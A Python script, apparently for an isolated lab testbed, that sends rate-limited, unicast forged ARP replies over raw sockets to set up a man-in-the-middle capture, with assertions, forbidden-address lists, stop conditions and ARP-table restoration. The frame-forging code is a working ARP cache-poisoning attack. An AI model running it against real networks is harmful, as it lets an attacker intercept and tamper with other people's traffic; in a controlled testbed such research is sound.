#!/usr/bin/env python3
"""Directed, rate-limited, UNICAST ARP spoofing for the MITM capture session.

Runs on the Pi inside the isolated testbed. Pure stdlib (AF_PACKET), no scapy.

Hard guardrails (asserted, not merely documented):
  * never sends a forged ARP reply to 192.168.1.1 or 192.168.1.102;
    their IPs and MACs are in FORBIDDEN_* sets;
  * never impersonates the gateway MAC; sender MAC must be the attacker's own
    real interface MAC (checked against /sys/class/net/<iface>/address);
  * ethernet destination MUST be an exact unicast MAC (no ff:ff:... flood);
  * does not enable ip_forward, change routes, or emit ICMP redirects;
    host network state is snapshotted before/after;
  * 1 reply / s / target, bounded by --duration and --max-frames;
  * stops on station-side stop-file or repeated guard-ping failure;
  * ALWAYS sends correct ARP replies to restore both targets in a finally block.

    python3 mitm_arp.py --config /home/lk/testbed_b/mitm_config.json \
        --duration 20 --stop-file /home/lk/testbed_b/STOP \
        --log /home/lk/testbed_b/results/mitm_guard.jsonl
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import socket
import struct
import subprocess
import sys
import time

FORBIDDEN_IPS = {"192.168.1.1", "192.168.1.102"}
FORBIDDEN_MACS = {"48:5f:08:e5:db:a0", "cc:96:e5:3c:48:a1"}
ETH_P_ARP = 0x0806


def mac_bytes(s):
    return bytes.fromhex(s.replace(":", "").replace("-", "").lower())


def ip_bytes(s):
    return socket.inet_aton(s)


def is_unicast(mac):
    b = mac_bytes(mac)
    return b != b"\xff" * 6 and not (b[0] & 1)


def arp_reply(dst_mac, src_mac, sender_ip, target_ip):
    """Single directed ARP reply: 'sender_ip is at src_mac', sent to dst_mac."""
    assert is_unicast(dst_mac), "broadcast/multicast destination forbidden"
    assert is_unicast(src_mac), "sender MAC must be unicast"
    assert sender_ip not in FORBIDDEN_IPS and target_ip not in FORBIDDEN_IPS
    assert dst_mac.lower() not in FORBIDDEN_MACS and src_mac.lower() not in FORBIDDEN_MACS
    eth = mac_bytes(dst_mac) + mac_bytes(src_mac) + struct.pack("!H", 0x0806)
    arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2) \
        + mac_bytes(src_mac) + ip_bytes(sender_ip) \
        + mac_bytes(dst_mac) + ip_bytes(target_ip)
    return eth + arp


def host_state():
    def rd(p):
        with open(p, "r", encoding="utf-8") as f:
            return f.read().strip()
    routes = subprocess.run(["ip", "route"], capture_output=True, text=True).stdout
    return {"ip_forward": rd("/proc/sys/net/ipv4/ip_forward"),
            "send_redirects": rd("/proc/sys/net/ipv4/conf/all/send_redirects"),
            "route_hash": hashlib.sha256(routes.encode()).hexdigest()[:16]}


def guard_ping(ip):
    if not ip:
        return True
    r = subprocess.run(["ping", "-c", "1", "-W", "1", ip],
                       capture_output=True, text=True, timeout=5)
    return r.returncode == 0


def log(fh, event, **kw):
    rec = {"ts": time.time(), "event": event, **kw}
    fh.write(json.dumps(rec, ensure_ascii=False) + "\n")
    fh.flush()
    print("MITM_GUARD " + json.dumps(rec, ensure_ascii=False), flush=True)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--config", required=True)
    ap.add_argument("--duration", type=float, default=20.0)
    ap.add_argument("--rate", type=float, default=1.0, help="replies per second per target")
    ap.add_argument("--max-frames", type=int, default=64)
    ap.add_argument("--stop-file", default="")
    ap.add_argument("--guard-ping", default="")
    ap.add_argument("--log", required=True)
    a = ap.parse_args()

    with open(a.config, "r", encoding="utf-8") as fh:
        cfg = json.load(fh)
    iface = cfg["iface"]
    with open(f"/sys/class/net/{iface}/address", "r", encoding="utf-8") as fh:
        own_mac = fh.read().strip().lower()
    assert cfg["attacker_mac"].lower() == own_mac, \
        "attacker_mac must equal the real capture interface MAC (no gateway-MAC impersonation)"
    targets = cfg["targets"]            # [{ip, mac, claimed_ip, claimed_real_mac}]
    assert 0 < len(targets) <= cfg.get("max_targets", 2)
    for t in targets:
        assert is_unicast(t["mac"]) and is_unicast(t["claimed_real_mac"])
        assert t["ip"] not in FORBIDDEN_IPS and t["claimed_ip"] not in FORBIDDEN_IPS
        assert t["mac"].lower() not in FORBIDDEN_MACS
        assert t["claimed_real_mac"].lower() not in FORBIDDEN_MACS
        # claim must actually be a lie (real owner differs from advertised MAC)
        assert t["claimed_real_mac"].lower() != own_mac

    pre = host_state()
    assert pre["ip_forward"] == "0", "ip_forward must be 0"
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ARP))
    sock.bind((iface, 0))
    os.makedirs(os.path.dirname(a.log) or ".", exist_ok=True)
    n_sent, ping_fails, t0 = 0, 0, time.time()
    reason = "duration_elapsed"
    with open(a.log, "a", encoding="utf-8") as lf:
        log(lf, "start", iface=iface, own_mac=own_mac, targets=targets,
            rate=a.rate, duration=a.duration, pre_state=pre, topology=cfg.get("topology"))
        try:
            while time.time() - t0 < a.duration:
                if a.stop_file and os.path.exists(a.stop_file):
                    reason = "station_stop_file"
                    break
                if a.guard_ping and not guard_ping(a.guard_ping):
                    ping_fails += 1
                    log(lf, "guard_ping_fail", consecutive=ping_fails)
                    if ping_fails >= 2:
                        reason = "guard_ping_failure"
                        break
                else:
                    ping_fails = 0
                for t in targets:
                    frame = arp_reply(t["mac"], cfg["attacker_mac"],
                                      t["claimed_ip"], t["ip"])
                    sock.send(frame)
                    n_sent += 1
                    log(lf, "unicast_reply", dst_mac=t["mac"], target_ip=t["ip"],
                        claimed_ip=t["claimed_ip"], sender_mac=cfg["attacker_mac"],
                        frame_bytes=len(frame))
                    if n_sent >= a.max_frames:
                        reason = "max_frames"
                        break
                if reason != "duration_elapsed":
                    break
                time.sleep(max(0.05, 1.0 / a.rate))
        finally:
            # Restore BOTH targets with the correct IP->MAC mapping, repeated 3x.
            for rep in range(3):
                for t in targets:
                    frame = arp_reply(t["mac"], t["claimed_real_mac"],
                                      t["claimed_ip"], t["ip"])
                    sock.send(frame)
                    log(lf, "restore_reply", repetition=rep + 1, dst_mac=t["mac"],
                        target_ip=t["ip"], claimed_ip=t["claimed_ip"],
                        correct_sender_mac=t["claimed_real_mac"])
                time.sleep(0.2)
            sock.close()
            post = host_state()
            log(lf, "stop", reason=reason, frames_sent=n_sent,
                elapsed_s=round(time.time() - t0, 2), post_state=post,
                host_state_unchanged=(post == pre), restored=True)
            if post != pre:
                print("GUARD_FAIL host state changed", file=sys.stderr)
                sys.exit(3)
    print(f"MITM_DONE reason={reason} frames={n_sent} restored=True")


if __name__ == "__main__":
    main()
